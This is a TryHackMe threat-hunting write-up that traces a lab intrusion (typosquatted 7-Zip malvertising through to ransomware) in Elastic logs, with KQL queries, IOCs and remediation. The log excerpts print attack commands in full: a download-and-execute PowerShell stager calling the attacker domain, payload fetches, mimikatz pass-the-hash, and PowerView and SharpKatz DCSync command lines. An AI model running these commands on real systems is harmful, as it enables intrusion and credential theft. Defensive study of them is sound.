---
title: "TryHackMe: Hunt Me II: Typo Squatters - Elastic SIEM & Active Directory Attack Chain"
description: "A SOC threat-hunting and incident investigation write-up reconstructing a typosquatted 7-Zip malvertising intrusion, LSASS credential theft, privilege escalation, DCSync, and ransomware impact across workstations and Active Directory."
date: 2026-12-12
platform: "TryHackMe"
difficulty: "Medium"
category: "Threat Hunting / SIEM"
tags: ["elastic", "kibana", "kql", "threat-hunting", "active-directory", "ransomware", "typosquatting", "sysmon", "dcsync"]
featured: true
draft: false
tools: ["Elastic / Kibana Discover", "KQL", "Winlogbeat", "Sysmon"]
room_url: "https://tryhackme.com/room/typosquatters"
---

# Hunt Me II: Typo Squatters — CTF Writeup

---

## Scenario Overview

Perry, a software developer, received an encrypted 7z archive from his boss with source code to finish that day. His workstation had no tool to open it, so he searched for one and clicked the **first search result without validating it**. On September 26, 2023, a security analyst noticed unusual activity on that workstation in the endpoint and network logs. The task is to investigate the workstation and assess the impact of the compromise.

### The lure

The search results (from the screenshot provided with the room) for `7zip`:

| Position | Label | Domain |
|---|---|---|
| 1 | **Sponsored** — "7-zip", "Download 7-Zip 23.01 ..." | `https://www.7zipp.org` |
| 2 | "7-Zip", same description text | `https://www.7-zip.org` (the real site) |

The malicious domain `7zipp.org` differs from the real `7-zip.org` by an extra `p` and a missing hyphen, and the ad copies the real site's description word for word. Because it was a paid ad placed above the genuine result, it was the first thing Perry clicked. This is **typosquatting delivered through malvertising**.

### Investigation approach

Everything was done in Elastic Discover on `winlogbeat-*` with KQL: first the browser download artifacts, then DNS and PowerShell events for the domain, then process creation for the installer, then the PowerShell script blocks, the service installation, the credential theft and the lateral movement. For each step the process fields (`process.*`, `parent.*`), the PowerShell fields (`powershell.*`) and the host fields (`host.*`) were inspected.

### Event types used

| Source | Meaning |
|---|---|
| Sysmon Process Create | A process started: image, command line, parent, user, hashes |
| Sysmon File Create (`event.code: 11`) | A file was created |
| Sysmon File Stream Created | A stream such as `Zone.Identifier` was created |
| PowerShell pipeline execution details | What a PowerShell pipeline ran (commands, parameters, context) |
| Security `4672` | Special privileges assigned to a new logon |

---

## Attack Chain Overview

```
[1] Malvertising + typosquat (14:22)
    └─ Sponsored result → http://www.7zipp.org/a/7z2301-x64.msi (206.189.34.218)

[2] Execution as SYSTEM (14:23)
    └─ msiexec (PID 2532) installs the MSI
    └─ MSI custom action MSI542E.tmp → powershell iex(iwr http://www.7zipp.org/a/7z.ps1 -useb)

[3] Cover + Persistence (14:23)
    └─ Legitimate 7-Zip installer downloaded to C:\Windows\Temp\7zlegit.exe
    └─ Payload 7zipp.exe → C:\Program Files\7-zip\
    └─ sc create 7zService (auto-start, LocalSystem) → sc start 7zService

[4] Credential theft (14:29)
    └─ Invoke-PowerExtract (LSASS dump parsing)
    └─ mimikatz sekurlsa::pth as james.cromwell

[5] Account takeover (14:46 → 15:15)
    └─ net users /domain anna.jones pwn3dpw!!!  (password reset)
    └─ anna.jones active on WKSTN-02 (4672)
    └─ SSF\itadmin credentials → Add-DomainGroupMember 'AD Recovery' -Members anna.jones

[6] Domain compromise (≈15:37)
    └─ Invoke-SharpKatz DCSync of damian.hall (DC-01)
    └─ mimikatz sekurlsa::pth as damian.hall

[7] Impact (15:41 → 15:45)
    └─ bomb.exe via WinRM on WKSTN-03 and WKSTN-02 (46 file-create events)
```

From the download to the last ransomware file event is about **1 hour 23 minutes**.

---

## Question 1 — What is the URL of the malicious software downloaded by the victim user?

### KQL Query

```kql
process.name: chrome.exe AND http
```

### Observed Telemetry

A file-stream event written by Chrome shows where the download came from:

| Field | Value |
|---|---|
| Event | File stream created (`Zone.Identifier`) |
| `UtcTime` / `CreationUtcTime` | `2023-09-26 14:22:07.433` / `2023-09-26 14:22:02.685` |
| User | `SSF\perry.parsons` |
| Process | `chrome.exe` (PID `2036`), `C:\Program Files\Google\Chrome\Application\chrome.exe` |
| Process GUID | `{f27ff40b-e90f-6512-8705-000000004802}` |
| `TargetFilename` | `C:\Users\perry.parsons\Downloads\7z2301-x64.msi:Zone.Identifier` |
| Contents | `[ZoneTransfer]` `ZoneId=3`, `HostUrl=http://www.7zipp.org/a/7z2301-x64.msi` |
| MD5 | `32458A10BEFD87D6B73DCC235F18D233` |
| SHA-256 | `7E8388AAED184A3FFFCE81AFDBF3831AD1F144A5CA343CFCF85605A0EBF6DA47` |

The `Zone.Identifier` stream (Mark of the Web) records where Windows believes a downloaded file came from: `ZoneId=3` is the Internet zone and `HostUrl` is the exact download URL. The file was fetched over plain HTTP from the typosquatted domain.

**MITRE ATT&CK:** T1583.008 — Acquire Infrastructure: Malvertising | T1204.002 — User Execution: Malicious File

### Answer

```
http://www.7zipp.org/a/7z2301-x64.msi
```
![Answer](../images/Hunt-Me-II:Typo-Squatters-1.png)

---

## Question 2 — What is the IP address of the domain hosting the malware?

### KQL Query

```kql
*7zipp.org*
```

### Observed Telemetry

The wildcard search returned **311 hits** across `winlogbeat-*`. The `dns.*` fields (8 available: `dns.answers.data`, `dns.answers.type`, `dns.question.name`, `dns.question.registered_domain`, `dns.question.subdomain`, `dns.question.top_level_domain`, `dns.resolved_ip`, `sysmon.dns.status`) show:

| Field | Value |
|---|---|
| `dns.resolved_ip` top value | `206.189.34.218` (100% of the 9 records that have the field, out of 311) |

Other events matching the domain show the infection chain beginning (more in Q4):

| Time | Process | Note |
|---|---|---|
| `14:22:07.433` | `chrome.exe` (PID 2036) | The download |
| `14:23:02.228` | `powershell.exe` (PID 4248) | First PowerShell activity |
| `14:23:02.935` | `powershell.exe` (PID 4248) | Parent `C:\Windows\Installer\MSI542E.tmp`, command `powershell.exe iex(iwr http://www.7zipp.org/a/7z.ps1 -useb)` |

The same IP serves the payload later (`http://206.189.34.218/a/7zipp.exe`, Q6), so the attacker's infrastructure sits behind this one address.

### Answer

```
206.189.34.218
```
![Answer](../images/Hunt-Me-II:Typo-Squatters-2.png)

---

## Question 3 — What is the PID of the process that executed the malicious software?

### KQL Query

```kql
*7z2301-x64.msi*
```

### Observed Telemetry (16 hits)

The process-creation event for the installer:

| Field | Value |
|---|---|
| Time | `2023-09-26 14:23:00.817` |
| Image | `C:\Windows\System32\msiexec.exe` (Windows Installer, Microsoft Corporation) |
| **PID** | **`2532`** |
| Command line | `"C:\Windows\System32\msiexec.exe" /i "C:\Users\perry.parsons\Downloads\7z2301-x64.msi"` |
| Working directory | `C:\Users\perry.parsons\Downloads\` |
| User / integrity | `SSF\perry.parsons` / Medium |
| Hashes | MD5 `42EF74736B3AD2F2A77F8D8768CAD0F4`, SHA-256 `756306B5324BE39C91DE8B6E4CC64E1D1103473CEA05B49F45E18CDED747606E` |
| Parent | `C:\Program Files\Google\Chrome\Application\chrome.exe` (PID `7008`) |

`msiexec.exe` is how Windows installs `.msi` packages, so the MSI "ran" as `msiexec.exe /i <file>`. It started 53 seconds after the download. Its parent is Chrome, which means the user opened the MSI straight from the browser. The parent Chrome process (PID `7008`) differs from the one that wrote the download stream (PID `2036`); Chrome runs several processes, so this is expected.

**MITRE ATT&CK:** T1218.007 — System Binary Proxy Execution: Msiexec

### Answer

```
2532
```
![Answer](../images/Hunt-Me-II:Typo-Squatters-3.png)

---

## Question 4 — Another remote file was downloaded and executed. What is the full command line?

### KQL Query

```kql
process.name: powershell.exe AND http
```

### Observed Telemetry (184 hits)

| Field | Value |
|---|---|
| Time | `2023-09-26 14:23:02.935` |
| Image | `C:\Windows\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` (PID `4248`) |
| **Command line** | **`powershell.exe iex(iwr http://www.7zipp.org/a/7z.ps1 -useb)`** |
| User / integrity | `NT AUTHORITY\SYSTEM` / System |
| Parent | `C:\Windows\Installer\MSI542E.tmp` (PID `10012`), also `SYSTEM` |
| Host | `WKSTN-03` (`WKSTN-03.swiftspendfinancial.thm`), `172.16.1.152`, MAC `06:1e:40:0e:b8:51`, x86_64 |

**Reading it:**

| Part | Meaning |
|---|---|
| `iwr http://www.7zipp.org/a/7z.ps1 -useb` | `Invoke-WebRequest` of the script (`-useb` is `-UseBasicParsing`) |
| `iex(...)` | `Invoke-Expression`: runs the downloaded text immediately, in memory |

The parent `MSI542E.tmp` is a file Windows Installer extracts while running the package, so this PowerShell was launched by the MSI itself, 2.1 seconds after `msiexec` started. Perry ran the installer as a normal user, but the process it launched runs as `NT AUTHORITY\SYSTEM` at System integrity (the Windows Installer service runs installs with that context). From here on, the attacker has full local control of the workstation.

**MITRE ATT&CK:** T1059.001 — PowerShell | T1105 — Ingress Tool Transfer

### Answer

```
powershell.exe iex(iwr http://www.7zipp.org/a/7z.ps1 -useb)
```
![Answer](../images/Hunt-Me-II:Typo-Squatters-4.png)

---

## Question 5 — What is the full path of the legitimate installer the script also installed?

### KQL Query

```kql
*7z.ps1*
```

### Observed Telemetry (28 hits)

The PowerShell pipeline execution events for the script show each command it ran:

| Field | Value |
|---|---|
| Command (`powershell.command.value`) | `iwr https://www.7-zip.org/a/7z2301-x64.exe -outfile C:\Windows\Temp\7zlegit.exe;` |
| `SequenceNumber` | `17` |
| `UserId` | `SSF\SYSTEM` |
| `HostApplication` | `powershell.exe iex(iwr http://www.7zipp.org/a/7z.ps1 -useb)` |
| `RunspaceId` | `9a39b727-f582-42e4-b026-9febc29b915f` |
| Parameter binding | `Uri = https://www.7-zip.org/a/7z2301-x64.exe`, `OutFile = C:\Windows\Temp\7zlegit.exe` |

The script downloads the **real** 7-Zip installer from the genuine `7-zip.org` site, so Perry ends up with a working copy of the application he wanted and has no reason to suspect anything. The file is saved as `C:\Windows\Temp\7zlegit.exe`.

### Answer

```
C:\Windows\Temp\7zlegit.exe
```
![Answer](../images/Hunt-Me-II:Typo-Squatters-5.png)

---

## Question 6 — What is the name of the service that was installed?

### KQL Query

```kql
*7z.ps1*
```

### Observed Telemetry

**Step 1 — the payload is downloaded** (`SequenceNumber=21`, same runspace as Q5):

```
iwr http://206.189.34.218/a/7zipp.exe -outfile 'C:\Program Files\7-zip\7zipp.exe';
```

**Step 2 — the service is created** (Process Create, `2023-09-26 14:23:23.114`):

| Field | Value |
|---|---|
| Image | `C:\Windows\SysWOW64\sc.exe` (PID `9892`) |
| Command line | `"C:\Windows\system32\sc.exe" create 7zService binpath= "C:\Program Files\7-zip\7zipp.exe" start=auto obj=LocalSystem` |

| Part | Meaning |
|---|---|
| `create 7zService` | Service name |
| `binpath= "C:\Program Files\7-zip\7zipp.exe"` | The payload becomes the service executable |
| `start=auto` | Starts automatically at every boot |
| `obj=LocalSystem` | Runs as `LocalSystem` |

The name `7zService` and the folder `C:\Program Files\7-zip\` are chosen to look like part of the 7-Zip install. The payload came from the attacker's own IP, over plain HTTP.

**MITRE ATT&CK:** T1543.003 — Create or Modify System Process: Windows Service | T1036.004 — Masquerading: Masquerade Task or Service

### Answer

```
7zService
```
![Answer](../images/Hunt-Me-II:Typo-Squatters-6.png)

---

## Question 7 — What is the username of the account that executed the service?

### KQL Query

```kql
*7z.ps1*
```

### Observed Telemetry

The service was started 24 seconds after it was created (`2023-09-26 14:23:47.267`):

| Field | Value |
|---|---|
| Image | `C:\Windows\SysWOW64\sc.exe` (PID `10316`) |
| Command line | `"C:\Windows\system32\sc.exe" start 7zService` |
| User / integrity | `NT AUTHORITY\SYSTEM` / System |
| Parent | `powershell.exe` (PID `4248`), command `powershell.exe iex(iwr http://www.7zipp.org/a/7z.ps1 -useb)`, user `NT AUTHORITY\SYSTEM` |

Two pieces of evidence agree on the account:
- the `sc start` command was run by `NT AUTHORITY\SYSTEM`;
- the service was registered with `obj=LocalSystem` (Q6), which is the account the service itself runs as.

So the implant runs as `SYSTEM`, the highest privilege on the machine, and as an auto-start service it comes back after every reboot.

### Answer

```
SYSTEM
```
![Answer](../images/Hunt-Me-II:Typo-Squatters-7.png)

---

## Question 8 — What tool did the attacker use to parse the LSASS dump and harvest credentials?

### KQL Query

```kql
*lsass.dmp*
```

### Observed Telemetry (1 hit)

Inspecting the `powershell.*` fields (`powershell.command.value`, `powershell.file.script_block_text`) of the hit shows a script whose help text reads:

| Help field | Content |
|---|---|
| `.SYNOPSIS` | `Invoke-PowerExtract` |
| `.DESCRIPTION` | "Invoke-PowerExtract parses and extracts information (e.g. NT-hashes) from memory dumps of the LSASS process." |
| Author | Powerpointken (BSD 3-Clause) |
| `.PARAMETER PathToDMP` | Full path to the dump of the lsass process |
| `.EXAMPLE` | `Invoke-PowerExtract -PathToDMP C:\temp\lsass.dmp` |

The search matches on the string `lsass.dmp` inside the script's own help text, so this proves the tool was loaded and logged by PowerShell. It does not by itself show which dump file the attacker parsed; `C:\temp\lsass.dmp` is the documentation's example path.

The tool is a pure-PowerShell parser: the attacker dumps LSASS memory, then parses the dump offline or in memory to get NT hashes, instead of running Mimikatz's `sekurlsa::logonpasswords` directly.

**MITRE ATT&CK:** T1003.001 — OS Credential Dumping: LSASS Memory

### Answer

```
Invoke-PowerExtract
```
![Answer](../images/Hunt-Me-II:Typo-Squatters-8.png)

---

## Question 9 — What credential pair did the attacker use after the credential dumping?

### KQL Query

```kql
*sekurlsa*
```

### Observed Telemetry (29 hits)

Two pass-the-hash executions of Mimikatz appear:

| | First | Second |
|---|---|---|
| Time | `14:29:43.458` | `15:37:08.365` |
| Image | `C:\Windows\Temp\m\x64\mimikatz.exe` (PID `6804`) | `C:\Users\anna.jones\Downloads\m\x64\mimikatz.exe` (PID `5220`) |
| Command | `.\mimikatz.exe 'sekurlsa::pth /user:james.cromwell /domain:swiftspendfinancial.thm /ntlm:B852A0B8BD4E00564128E0A5EA2BC4CF /run:powershell.exe' 'exit'` | `"...\mimikatz.exe" "sekurlsa::pth /user:damian.hall /domain:swiftspendfinancial.thm /ntlm:eb1892cb0a163e122bc71be173c66fed /run:powershell.exe" exit` |
| Account | `james.cromwell` | `damian.hall` |
| NTLM hash | `B852A0B8BD4E00564128E0A5EA2BC4CF` | `eb1892cb0a163e122bc71be173c66fed` |

![Answer](../images/Hunt-Me-II:Typo-Squatters-9.png)

![Answer](../images/Hunt-Me-II:Typo-Squatters-10.png)

The question asks for the pair used **right after the credential dumping**, which is the first one, six minutes after the service started (14:23:47 → 14:29:43). `sekurlsa::pth` is **pass-the-hash**: Mimikatz starts a new `powershell.exe` using the account's NTLM hash instead of its password, so the attacker never needs the plaintext. The second pair (`damian.hall`) belongs to the later domain-admin stage (Q13–Q14).

The ProcessGUID prefix of the first event (`f27ff40b`) is the same one that `WKSTN-03`'s earlier events carry, so it fits an execution on `WKSTN-03`; the second event's prefix (`9e7a9aa0`) matches `anna.jones`'s activity on `WKSTN-02`.

**MITRE ATT&CK:** T1550.002 — Use Alternate Authentication Material: Pass the Hash

### Answer

```
james.cromwell:B852A0B8BD4E00564128E0A5EA2BC4CF
```
![Answer](../images/Hunt-Me-II:Typo-Squatters-9.png)

---

## Question 10 — What is the new password the attacker set on another user's account?

### KQL Query

```kql
*net.exe*
```

### Observed Telemetry (20 hits)

| Field | Value |
|---|---|
| Time | `2023-09-26 14:46:08.931` |
| Image | `C:\Windows\System32\net.exe` (PID `8120`) |
| Command line | `"C:\Windows\system32\net.exe" users /domain anna.jones pwn3dpw!!!` |
| `process.parent.args` | `-C net users /domain anna.jones pwn3dpw!!!` |
| MD5 / SHA-256 | `ae61d8f04bcde8158304067913160b31` / `25c8266d2bc1d5626dcdf72419838b397d28d44d00ac09f02ff4e421b43ec369` |

`net users` with a username and a password changes that user's password; with `/domain`, the change is made in Active Directory. The parent arguments (`-C net users ...`) show it was typed into a PowerShell session. The target is `anna.jones` and the new password is `pwn3dpw!!!`. This happened 16 minutes after the `james.cromwell` pass-the-hash, which fits `james.cromwell` having the rights to reset her password. The next step (Q11) shows `anna.jones` active on another workstation.

**MITRE ATT&CK:** T1098 — Account Manipulation

### Answer

```
pwn3dpw!!!
```
![Answer](../images/Hunt-Me-II:Typo-Squatters-11.png)

---

## Question 11 — On which workstation was the new account used?

### KQL Query

```kql
event.code: 4672 AND user.name: anna.jones
```

### Observed Telemetry (55 hits)

`4672` is "special privileges assigned to new logon": it records that a logon session for `anna.jones` was given elevated rights. Inspecting `host.hostname` (1 of the 12 `host.*` fields) on the visible rows gives one value:

| Field | Value |
|---|---|
| `host.hostname` | `WKSTN-02` |
| Timestamps (visible rows) | `14:55:03.375` → `14:56:08.327` |

The first one is about 9 minutes after the password reset at 14:46:08. The attacker moved from `WKSTN-03` to `WKSTN-02` with the account whose password he had just set.

**MITRE ATT&CK:** T1078.002 — Valid Accounts: Domain Accounts

### Answer

```
WKSTN-02
```
![Answer](../images/Hunt-Me-II:Typo-Squatters-12.png)

---

## Question 12 — What new credentials were discovered (username with domain, and password)?

### KQL Query

```kql
*PSCredential* AND user.name: anna.jones
```

### Observed Telemetry (307 hits)

| Field | Value |
|---|---|
| Time | `2023-09-26 15:15:34.305` |
| Image | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` (PID `3836`) |
| User | `SSF\anna.jones` |
| Working directory | `C:\Users\anna.jones\Downloads\` |

Command line:

```powershell
-C $username='SSF\itadmin'; $password='NoO6@39Sk0!';
$securePassword = ConvertTo-SecureString $password -AsPlainText -Force;
$new_creds = New-Object System.Management.Automation.PSCredential $username, $securePassword;
iex(iwr https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1 -useb);
Add-DomainGroupMember -Identity 'AD Recovery' -Members anna.jones -Credential $new_creds -Verbose
```

**What it does:**

1. Builds a PSCredential object from the `SSF\itadmin` account and its plaintext password.
2. Loads **PowerView** in memory from PowerSploit.
3. Uses `itadmin`'s credentials to **add `anna.jones` to the `AD Recovery` group**.

The plaintext password is visible in the process command line. The report shows where the credentials appear, not how the attacker found them on `WKSTN-02`. Putting `anna.jones` into `AD Recovery` is the privilege escalation step; the next step (DCSync from her session) suggests the group gave her the rights she needed, though the logs shown don't state which permission that group carries.

**MITRE ATT&CK:** T1098 — Account Manipulation | T1059.001 — PowerShell

### Answer

```
SSF\itadmin:NoO6@39Sk0!
```
![Answer](../images/Hunt-Me-II:Typo-Squatters-13.png)

---

## Question 13 — Aside from mimikatz, what PowerShell script dumped the domain admin's hash?

### KQL Query

```kql
*ps1* AND user.name: anna.jones AND *damian*
```

### Observed Telemetry (151 hits)

The PowerShell pipeline execution details show the command line:

```powershell
iex(iwr https://raw.githubusercontent.com/S3cur3Th1sSh1t/PowerSharpPack/master/PowerSharpBinaries/Invoke-SharpKatz.ps1 -useb);
Invoke-Sharpkatz -Command --Command dcsync --Domain swiftspendfinancial.thm --DomainController DC-01.swiftspendfinancial.thm --User damian.hall
```

| Context field | Value |
|---|---|
| `UserId` | `SSF\anna.jones` |
| `HostName` | `ConsoleHost` |
| `SequenceNumber` | `15` |
| `RunspaceId` | `da1c25b7-52bd-47ae-9cb9-a73d32828839` |

**SharpKatz** is a .NET port of Mimikatz functions, and `Invoke-SharpKatz.ps1` is its PowerShell wrapper. The command uses `dcsync`: it asks the domain controller `DC-01` to *replicate* the credentials of `damian.hall` as if it were another domain controller, so no code needs to run on the DC itself. Replication rights are normally restricted to domain controllers and a few privileged groups, which is why the attacker first put `anna.jones` into `AD Recovery`.

**MITRE ATT&CK:** T1003.006 — OS Credential Dumping: DCSync

### Answer

```
Invoke-SharpKatz.ps1
```
![Answer](../images/Hunt-Me-II:Typo-Squatters-14.png)

---

## Question 14 — What is the domain admin's AES256 hash from the credential dumping output?

### KQL Query

```kql
*Invoke-SharpKatz.ps1* AND *aes*
```

### Observed Telemetry (2 hits)

The DCSync output for the account:

| Field | Value |
|---|---|
| Account | `SWIFTSPENDFINANCIAL.THMdamian.hall` (default salt), RID `1166` |
| Object SID | `S-1-5-21-1758588195-1978320091-3977536038-1166` |
| Account control | `NORMAL_ACCOUNT`, `DONT_EXPIRE_PASSWD` |
| Password last changed | `7/10/2023 2:09:12 PM` |
| NTLM | `eb1892cb0a163e122bc71be173c66fed` |
| LM | `e0cfc4e258e0d383ccfbb5a8b5df9ff8` |
| `aes256_hmac` | `f28a16b8d3f5163cb7a7f7ed2c8f2cf0419f0b0c2e28c15f831d050f5edaa534` |
| `aes128_hmac` | `c3cf50bb6ca4dcc6bec3aed1909d35ae` |
| `des_cbc_md5` | `85c84c4957e34a10` |

The NTLM hash in this output (`eb1892cb...6fed`) is exactly the one used in the second pass-the-hash (Q9, `15:37:08`), so the DCSync data fed directly into the next step. The AES256 key is the one Kerberos uses for modern encryption types, and with it an attacker can request tickets as `damian.hall` without ever needing his password.

### Answer

```
f28a16b8d3f5163cb7a7f7ed2c8f2cf0419f0b0c2e28c15f831d050f5edaa534
```
![Answer](../images/Hunt-Me-II:Typo-Squatters-15.png)

---

## Question 15 — How many files were encrypted on all workstations?

### KQL Queries

**Find the ransomware execution under `damian.hall`:**

```kql
user.name: damian.hall AND process.name: *.exe AND NOT process.name: (*svchost.exe* OR *wsmprovhost* OR *conhost.exe*)
```
![Answer](../images/Hunt-Me-II:Typo-Squatters-16.png)

**Count the files it created:**

```kql
process.name: *bomb.exe AND event.code: 11
```

### Observed Telemetry

**Query 1 (16 hits):**

| Time | Process | Host | Detail |
|---|---|---|---|
| `15:40:44.159` – `15:40:44.184` | `HOSTNAME.EXE` (PIDs 7124, 7548) | `WKSTN-03` | Quick host check before the ransomware |
| `15:41:51.778` – `15:41:51.803` | `bomb.exe` (PIDs 8068, 8920) | `WKSTN-03` | `"C:\Users\perry.parsons\bomb.exe"`, parent `wsmprovhost.exe -Embedding` |
| `15:43:50.405` – `15:43:50.411` | `bomb.exe` (PIDs 7372, 6920) | `WKSTN-03` | Second run, same path |
| `15:45:07.684` – `15:45:07.698` | `bomb.exe` (PIDs 7616, 7936) | `WKSTN-02` | `"C:\Users\anna.jones\bomb.exe"`, parent `wsmprovhost.exe -Embedding` |

`wsmprovhost.exe -Embedding` is the Windows Remote Management host process, so `bomb.exe` was launched through **PowerShell remoting** with the domain admin's session (`damian.hall`), once per workstation.

**Query 2 — file-create events by `bomb.exe`:**

| Total | Hosts | Visible timestamps |
|---|---|---|
| **46 hits** | `WKSTN-03` and `WKSTN-02` | `15:43:50.540` – `15:43:50.547` (PID 7372, `WKSTN-03`) and `15:45:07.729` – `15:45:07.807` (PID 7616, `WKSTN-02`) |

Each file-create event by `bomb.exe` is one file written by the ransomware, and the total across both workstations is 46. The report doesn't give a per-workstation split.

**MITRE ATT&CK:** T1021.006 — Remote Services: Windows Remote Management | T1486 — Data Encrypted for Impact | T1082 — System Information Discovery (`hostname`)

### Answer

```
46
```
![Answer](../images/Hunt-Me-II:Typo-Squatters-17.png)

---

## Full Attack Timeline (September 26, 2023)

| Time | Host | Event |
|---|---|---|
| `14:22:02.685` / `14:22:07.433` | WKSTN-03 | Chrome writes `7z2301-x64.msi:Zone.Identifier` (`HostUrl=http://www.7zipp.org/a/7z2301-x64.msi`) |
| `14:23:00.817` | WKSTN-03 | `msiexec.exe /i` (PID 2532) |
| `14:23:02.935` | WKSTN-03 | `MSI542E.tmp` → `powershell.exe iex(iwr http://www.7zipp.org/a/7z.ps1 -useb)` as SYSTEM |
| — (SequenceNumber 17) | WKSTN-03 | Legitimate 7-Zip downloaded to `C:\Windows\Temp\7zlegit.exe` |
| — (SequenceNumber 21) | WKSTN-03 | `7zipp.exe` downloaded from `206.189.34.218` |
| `14:23:23.114` | WKSTN-03 | `sc create 7zService ... obj=LocalSystem` |
| `14:23:47.267` | WKSTN-03 | `sc start 7zService` |
| — | — | `Invoke-PowerExtract` loaded (parses the LSASS dump) |
| `14:29:43.458` | — | `sekurlsa::pth` as `james.cromwell` |
| `14:46:08.931` | — | `net users /domain anna.jones pwn3dpw!!!` |
| `14:55:03.375` – `14:56:08.327` | WKSTN-02 | `4672` for `anna.jones` |
| `15:15:34.305` | WKSTN-02 | `SSF\itadmin` PSCredential → `Add-DomainGroupMember 'AD Recovery' -Members anna.jones` |
| — | — | `Invoke-SharpKatz` DCSync of `damian.hall` against `DC-01` |
| `15:37:08.365` | WKSTN-02 | `sekurlsa::pth` as `damian.hall` |
| `15:40:44` | WKSTN-03 | `hostname.exe` under `damian.hall` |
| `15:41:51` / `15:43:50` | WKSTN-03 | `bomb.exe` via `wsmprovhost.exe` (two runs) |
| `15:45:07` | WKSTN-02 | `bomb.exe` via `wsmprovhost.exe`; file-create events |

Rows marked `—` have no timestamp in the captured evidence. The `Invoke-SharpKatz` DCSync must come before `15:37:08`, because the NTLM hash it returns is the one used in that pass-the-hash.

---

## Indicators of Compromise (IOCs)

| Type | Value | Description |
|---|---|---|
| Domain | `7zipp[.]org` | Typosquat of `7-zip.org`, delivered via a sponsored result |
| IP | `206[.]189[.]34[.]218` | Hosts the malware (MSI, script, payload) |
| URL | `hxxp[://]www[.]7zipp[.]org/a/7z2301-x64[.]msi` | Malicious installer |
| URL | `hxxp[://]www[.]7zipp[.]org/a/7z[.]ps1` | Stage-2 PowerShell script |
| URL | `hxxp[://]206[.]189[.]34[.]218/a/7zipp[.]exe` | Service payload |
| MD5 / SHA-256 | `32458A10BEFD87D6B73DCC235F18D233` / `7E8388AAED184A3FFFCE81AFDBF3831AD1F144A5CA343CFCF85605A0EBF6DA47` | Hashes recorded with the MSI's download stream |
| File | `C:\Windows\Installer\MSI542E.tmp` | Process that launched the stager |
| File | `C:\Windows\Temp\7zlegit.exe` | Legitimate installer used as cover |
| File | `C:\Program Files\7-zip\7zipp.exe` | Malicious service executable |
| Service | `7zService` (`start=auto`, `LocalSystem`) | Persistence |
| Tool | `C:\Windows\Temp\m\x64\mimikatz.exe` | Mimikatz on `WKSTN-03` |
| Tool | `C:\Users\anna.jones\Downloads\m\x64\mimikatz.exe` | Mimikatz on `WKSTN-02` (MD5 `29efd64dd3c7fe1e2b022b7ad73a1ba5`) |
| Script | `Invoke-PowerExtract`, `Invoke-SharpKatz.ps1`, `PowerView.ps1` | Credential and AD tooling |
| Account | `james.cromwell` — NTLM `B852A0B8BD4E00564128E0A5EA2BC4CF` | First account used via pass-the-hash |
| Account | `anna.jones` — password set to `pwn3dpw!!!` | Account taken over |
| Account | `SSF\itadmin` — `NoO6@39Sk0!` | Credentials found on `WKSTN-02` |
| Account | `damian.hall` — NTLM `eb1892cb0a163e122bc71be173c66fed`, AES256 `f28a16b8d3f5163cb7a7f7ed2c8f2cf0419f0b0c2e28c15f831d050f5edaa534` | Domain admin obtained via DCSync |
| Group | `AD Recovery` | `anna.jones` added to it |
| File | `C:\Users\perry.parsons\bomb.exe`, `C:\Users\anna.jones\bomb.exe` | Ransomware |
| Hosts | `WKSTN-03` (`172.16.1.152`), `WKSTN-02`, `DC-01` | Affected systems |

---

## Queries Reference

```kql
-- Q1: Browser download and MOTW
process.name: chrome.exe AND http

-- Q2: Everything related to the malicious domain (dns.* fields)
*7zipp.org*

-- Q3: Installer execution
*7z2301-x64.msi*

-- Q4: Remote PowerShell staging
process.name: powershell.exe AND http

-- Q5 / Q6 / Q7: Stage-2 script (downloads, service create/start)
*7z.ps1*

-- Q8: LSASS dump parser
*lsass.dmp*

-- Q9: Pass-the-hash
*sekurlsa*

-- Q10: Password reset
*net.exe*

-- Q11: Special privileges for the new account
event.code: 4672 AND user.name: anna.jones

-- Q12: Credential object and group change
*PSCredential* AND user.name: anna.jones

-- Q13: DCSync script
*ps1* AND user.name: anna.jones AND *damian*

-- Q14: DCSync output (AES keys)
*Invoke-SharpKatz.ps1* AND *aes*

-- Q15: Ransomware execution, then file-create count
user.name: damian.hall AND process.name: *.exe AND NOT process.name: (*svchost.exe* OR *wsmprovhost* OR *conhost.exe*)
process.name: *bomb.exe AND event.code: 11
```

---

## MITRE ATT&CK Mapping

| Phase | Technique ID | Technique Name | Evidence |
|---|---|---|---|
| Resource Development | T1583.008 | Acquire Infrastructure: Malvertising | Sponsored `7zipp.org` result |
| Execution | T1204.002 | User Execution: Malicious File | `msiexec /i 7z2301-x64.msi` |
| Defense Evasion | T1218.007 | System Binary Proxy Execution: Msiexec | MSI-launched stager |
| Execution | T1059.001 | PowerShell | `iex(iwr ...)` |
| Command & Control | T1105 | Ingress Tool Transfer | `7z.ps1`, `7zipp.exe`, PowerView, SharpKatz |
| Persistence / Privilege Escalation | T1543.003 | Create or Modify System Process: Windows Service | `7zService` as `LocalSystem` |
| Defense Evasion | T1036.004 | Masquerading: Masquerade Task or Service | `7zService`, `C:\Program Files\7-zip\` |
| Credential Access | T1003.001 | OS Credential Dumping: LSASS Memory | `Invoke-PowerExtract` |
| Lateral Movement | T1550.002 | Use Alternate Authentication Material: Pass the Hash | `sekurlsa::pth` |
| Persistence | T1098 | Account Manipulation | `net users` reset, `Add-DomainGroupMember` |
| Credential Access | T1003.006 | OS Credential Dumping: DCSync | `Invoke-Sharpkatz --Command dcsync` |
| Lateral Movement | T1021.006 | Remote Services: Windows Remote Management | `wsmprovhost.exe -Embedding` |
| Impact | T1486 | Data Encrypted for Impact | `bomb.exe` |

---

## Recommendations

1. **Contain** — isolate `WKSTN-03` and `WKSTN-02`, remove `7zService` and `C:\Program Files\7-zip\7zipp.exe`, and rebuild both workstations.
2. **Treat the domain as fully compromised** — `damian.hall` is a domain admin whose NTLM and AES keys were dumped. Reset his password twice (to invalidate Kerberos keys), reset `krbtgt` twice, and reset `james.cromwell`, `anna.jones` and `itadmin`.
3. **Review `AD Recovery`** — remove `anna.jones`, and audit who has replication rights ("Replicating Directory Changes") on the domain.
4. **Block the infrastructure** — `7zipp.org` and `206.189.34.218`, and hunt other hosts for contact with them.
5. **Stop malvertising downloads** — only allow software installs from an approved source or catalog; for a 7-Zip request, link users to the vendor site directly.
6. **Alert on MSI-spawned PowerShell** — `MSI*.tmp` launching `powershell.exe iex(iwr ...)` is a high-confidence detection.
7. **Alert on new services** — `sc create ... start=auto obj=LocalSystem` with a binary in `Program Files` created in the same minute it was downloaded.
